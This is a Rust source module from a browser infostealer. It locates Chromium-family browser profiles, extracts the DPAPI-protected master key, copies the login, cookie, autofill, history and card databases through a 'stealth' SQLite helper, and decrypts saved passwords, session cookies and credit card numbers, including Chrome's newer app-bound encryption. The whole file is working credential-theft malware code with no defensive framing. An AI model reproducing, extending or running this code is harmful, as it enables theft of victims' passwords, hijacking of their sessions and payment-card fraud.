use crate::crypto::{aes_gcm_decrypt, dpapi_decrypt, abe_decrypt};
use crate::sqlite_stealth;
use crate::config::CollectOpts;
use std::fs;
use std::path::{Path, PathBuf};
use md5::{Md5, Digest};

struct ChromiumProfile {
    name: &'static str,
    root: PathBuf,
}

fn profiles() -> Vec<ChromiumProfile> {
    let local = dirs::data_local_dir().unwrap_or_default();
    let roaming = dirs::data_dir().unwrap_or_default();
    let candidates = [
        ("chrome",  local.join("Google").join("Chrome").join("User Data")),
        ("edge",    local.join("Microsoft").join("Edge").join("User Data")),
        ("brave",   local.join("BraveSoftware").join("Brave-Browser").join("User Data")),
        ("opera",   roaming.join("Opera Software").join("Opera Stable")),
        ("opera_gx",roaming.join("Opera Software").join("Opera GX Stable")),
        ("vivaldi", local.join("Vivaldi").join("User Data")),
        ("yandex",  local.join("Yandex").join("YandexBrowser").join("User Data")),
        ("thorium", local.join("Thorium").join("User Data")),
    ];
    candidates.iter()
        .filter(|(_, p)| p.exists())
        .map(|(n, p)| ChromiumProfile { name: n, root: p.clone() })
        .collect()
}

fn master_key(profile: &ChromiumProfile) -> Option<Vec<u8>> {
    let state = profile.root.join("Local State");
    if !state.exists() { return None; }
    let data = fs::read_to_string(&state).ok()?;
    let json: serde_json::Value = serde_json::from_str(&data).ok()?;
    let b64 = json["os_crypt"]["encrypted_key"].as_str()?;
    use base64::Engine;
    let decoded = base64::engine::general_purpose::STANDARD.decode(b64).ok()?;
    if decoded.len() < 5 { return None; }
    dpapi_decrypt(&decoded[5..])
}

fn profile_dirs(root: &Path) -> Vec<PathBuf> {
    let mut out = vec![];
    if let Ok(rd) = fs::read_dir(root) {
        for e in rd.flatten() {
            let p = e.path();
            if p.is_dir() {
                let n = p.file_name().unwrap().to_string_lossy();
                if n == "Default" || n.starts_with("Profile ") {
                    out.push(p);
                }
            }
        }
    }
    out
}

fn unique_suffix(p: &Path) -> String {
    let mut h = Md5::new();
    h.update(p.to_string_lossy().as_bytes());
    format!("{:x}", h.finalize())[..8].to_string()
}

pub fn collect(base: &PathBuf, opts: &CollectOpts) -> String {
    let mut out = String::new();
    for prof in profiles() {
        let mk = master_key(&prof);
        for dir in profile_dirs(&prof.root) {
            if opts.passwords { out.push_str(&passwords(&prof, &dir, base, &mk)); }
            if opts.cookies   { out.push_str(&cookies(&prof, &dir, base, &mk)); }
            if opts.autofill  { out.push_str(&autofill(&prof, &dir, base)); }
            if opts.history   { out.push_str(&history(&prof, &dir, base)); }
            if opts.cards     { out.push_str(&cards(&prof, &dir, base, &mk)); }
        }
    }
    out
}

fn passwords(prof: &ChromiumProfile, dir: &Path, base: &PathBuf, mk: &Option<Vec<u8>>) -> String {
    let db = dir.join("Login Data");
    if !db.exists() { return String::new(); }
    let tmp = base.join(format!("{}_login_{}.db", prof.name, unique_suffix(dir)));
    if sqlite_stealth::copy_shared(&db, &tmp).is_err() { return String::new(); }
    let conn = match sqlite_stealth::open_stealth(&tmp) { Ok(c) => c, Err(_) => return String::new() };
    let mut stmt = match conn.prepare("SELECT origin_url, username_value, password_value FROM logins") {
        Ok(s) => s, Err(_) => return String::new()
    };
    let rows = stmt.query_map([], |r| Ok((
        r.get::<_, String>(0).unwrap_or_default(),
        r.get::<_, String>(1).unwrap_or_default(),
        r.get::<_, Vec<u8>>(2).unwrap_or_default(),
    ))).ok();
    let mut out = String::new();
    if let Some(rows) = rows {
        for r in rows.flatten() {
            let (url, user, enc) = r;
            if url.is_empty() || user.is_empty() { continue; }
            if let Some(p) = decrypt_pw(&enc, mk) {
                out.push_str(&format!("\n[{}] {url} | {user} | {p}", prof.name));
            }
        }
    }
    out
}

fn cookies(prof: &ChromiumProfile, dir: &Path, base: &PathBuf, mk: &Option<Vec<u8>>) -> String {
    let db = dir.join("Network").join("Cookies");
    let db = if db.exists() { db } else { dir.join("Cookies") };
    if !db.exists() { return String::new(); }
    let tmp = base.join(format!("{}_cookies_{}.db", prof.name, unique_suffix(dir)));
    if sqlite_stealth::copy_shared(&db, &tmp).is_err() { return String::new(); }
    let conn = match sqlite_stealth::open_stealth(&tmp) { Ok(c) => c, Err(_) => return String::new() };
    let mut stmt = match conn.prepare("SELECT host_key, name, encrypted_value FROM cookies") {
        Ok(s) => s, Err(_) => return String::new()
    };
    let rows = stmt.query_map([], |r| Ok((
        r.get::<_, String>(0).unwrap_or_default(),
        r.get::<_, String>(1).unwrap_or_default(),
        r.get::<_, Vec<u8>>(2).unwrap_or_default(),
    ))).ok();
    let mut out = String::new();
    if let Some(rows) = rows {
        for r in rows.flatten() {
            let (host, name, enc) = r;
            if let Some(v) = decrypt_pw(&enc, mk) {
                out.push_str(&format!("\n{host}\t{name}\t{v}"));
            }
        }
    }
    out
}

fn autofill(prof: &ChromiumProfile, dir: &Path, base: &PathBuf) -> String {
    let db = dir.join("Web Data");
    if !db.exists() { return String::new(); }
    let tmp = base.join(format!("{}_autofill_{}.db", prof.name, unique_suffix(dir)));
    if sqlite_stealth::copy_shared(&db, &tmp).is_err() { return String::new(); }
    let conn = match sqlite_stealth::open_stealth(&tmp) { Ok(c) => c, Err(_) => return String::new() };
    let mut out = String::new();
    if let Ok(mut stmt) = conn.prepare("SELECT name, value FROM autofill") {
        if let Ok(rows) = stmt.query_map([], |r| Ok((
            r.get::<_, String>(0).unwrap_or_default(),
            r.get::<_, String>(1).unwrap_or_default(),
        ))) {
            for row in rows.flatten() {
                out.push_str(&format!("\n[autofill/{}] {}: {}", prof.name, row.0, row.1));
            }
        }
    }
    out
}

fn history(prof: &ChromiumProfile, dir: &Path, base: &PathBuf) -> String {
    let db = dir.join("History");
    if !db.exists() { return String::new(); }
    let tmp = base.join(format!("{}_history_{}.db", prof.name, unique_suffix(dir)));
    if sqlite_stealth::copy_shared(&db, &tmp).is_err() { return String::new(); }
    let conn = match sqlite_stealth::open_stealth(&tmp) { Ok(c) => c, Err(_) => return String::new() };
    let mut out = String::new();
    if let Ok(mut stmt) = conn.prepare("SELECT url, title, visit_count FROM urls ORDER BY last_visit_time DESC LIMIT 500") {
        if let Ok(rows) = stmt.query_map([], |r| Ok((
            r.get::<_, String>(0).unwrap_or_default(),
            r.get::<_, String>(1).unwrap_or_default(),
            r.get::<_, i64>(2).unwrap_or(0),
        ))) {
            for row in rows.flatten() {
                out.push_str(&format!("\n[hist/{}] {} | {} | visits={}", prof.name, row.0, row.1, row.2));
            }
        }
    }
    out
}

fn cards(prof: &ChromiumProfile, dir: &Path, base: &PathBuf, mk: &Option<Vec<u8>>) -> String {
    let db = dir.join("Web Data");
    if !db.exists() { return String::new(); }
    let tmp = base.join(format!("{}_cards_{}.db", prof.name, unique_suffix(dir)));
    if sqlite_stealth::copy_shared(&db, &tmp).is_err() { return String::new(); }
    let conn = match sqlite_stealth::open_stealth(&tmp) { Ok(c) => c, Err(_) => return String::new() };
    let mut out = String::new();
    if let Ok(mut stmt) = conn.prepare(
        "SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards"
    ) {
        if let Ok(rows) = stmt.query_map([], |r| Ok((
            r.get::<_, String>(0).unwrap_or_default(),
            r.get::<_, i32>(1).unwrap_or(0),
            r.get::<_, i32>(2).unwrap_or(0),
            r.get::<_, Vec<u8>>(3).unwrap_or_default(),
        ))) {
            for row in rows.flatten() {
                let num = decrypt_pw(&row.3, mk).unwrap_or_else(|| "?".into());
                out.push_str(&format!("\n[card/{}] {} | {}/{} | {}", prof.name, row.0, row.1, row.2, num));
            }
        }
    }
    out
}

fn decrypt_pw(enc: &[u8], master: &Option<Vec<u8>>) -> Option<String> {
    if enc.is_empty() { return None; }
    // v20 = ABE (Chrome 127+)
    if enc.starts_with(b"v20") {
        let pt = abe_decrypt(enc)?;
        return String::from_utf8(pt).ok();
    }
    // v10/v11 = AES-GCM (Chrome v80+)
    if enc.len() > 15 && (enc.starts_with(b"v10") || enc.starts_with(b"v11")) {
        let key = master.as_ref()?;
        let nonce = &enc[3..15];
        let ct = &enc[15..];
        let pt = aes_gcm_decrypt(key, nonce, ct)?;
        return String::from_utf8(pt).ok();
    }
    // legacy DPAPI
    let pt = dpapi_decrypt(enc)?;
    String::from_utf8(pt).ok()
}
